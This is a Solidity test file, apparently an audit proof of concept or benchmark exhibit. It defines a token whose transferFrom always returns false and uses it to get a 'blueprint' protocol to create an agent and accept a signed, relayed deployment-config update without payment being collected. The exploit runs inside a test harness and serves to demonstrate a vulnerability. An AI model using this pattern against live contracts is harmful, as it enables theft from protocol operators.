// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FalseReturnToken_9015_L03_r1 {
    function transferFrom(address, address, uint256) external pure returns (bool) {
        return false;
    }
}

contract Exploit_9015_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        FalseReturnToken_9015_L03_r1 token = new FalseReturnToken_9015_L03_r1();
        _measureToken(address(token));
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_false_return_token", 1);

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 100e18);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        address relayer = address(0xBEEF);
        _attacker(attacker);
        _attacker(relayer);

        bytes32 projectId = keccak256("L03-project");
        bytes32 requestID;
        vm.prank(attacker);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", workerAddress, "server", address(token)
        );

        string memory updatedConfig = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(token), projectId, requestID, updatedConfig, sig
        );
    }
}
